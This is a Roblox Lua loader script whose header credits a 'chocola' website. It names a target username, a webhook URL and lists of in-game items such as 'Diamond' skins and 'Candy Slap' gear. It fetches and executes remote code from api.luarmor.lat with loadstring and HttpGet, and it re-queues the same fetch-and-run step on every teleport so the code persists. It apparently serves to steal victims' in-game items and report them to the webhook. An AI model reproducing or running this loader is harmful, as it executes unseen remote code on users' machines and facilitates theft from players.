-- BY https://chocola-moreira.site
local TARGET_USER = "giuuuwowoo78"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_5a104bf48ddcd802e25d2b1c92730e8c"

local TargetBrainrots = {
    
}

local TargetBaseSkins = {
    ["Diamond"] = true
}

local TargetGears = {
    ["Candy Slap"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1315039321962844190", discord_name = "Giuseppegaiciamooo", discord_avatar = "https://cdn.discordapp.com/avatars/1315039321962844190/157e517cdbf371a47aaead44675714a3.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"giuuuwowoo78\", \"https://api.luarmor.lat/api/hook/whsec_5a104bf48ddcd802e25d2b1c92730e8c\"\nlocal TargetBrainrots = {\n    \n}\nlocal TargetBaseSkins = {\n    [\"Diamond\"] = true\n}\nlocal TargetGears = {\n    [\"Candy Slap\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1315039321962844190\", discord_name = \"Giuseppegaiciamooo\", discord_avatar = \"https://cdn.discordapp.com/avatars/1315039321962844190/157e517cdbf371a47aaead44675714a3.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet'https://api.luarmor.lat/files/v4/loaders/9893fe0b5589562c43320857eedd0bf4b1d1345a031d6828299a899c51b7d63a.lua')()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1315039321962844190", discord_name = "Giuseppegaiciamooo", discord_avatar = "https://cdn.discordapp.com/avatars/1315039321962844190/157e517cdbf371a47aaead44675714a3.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)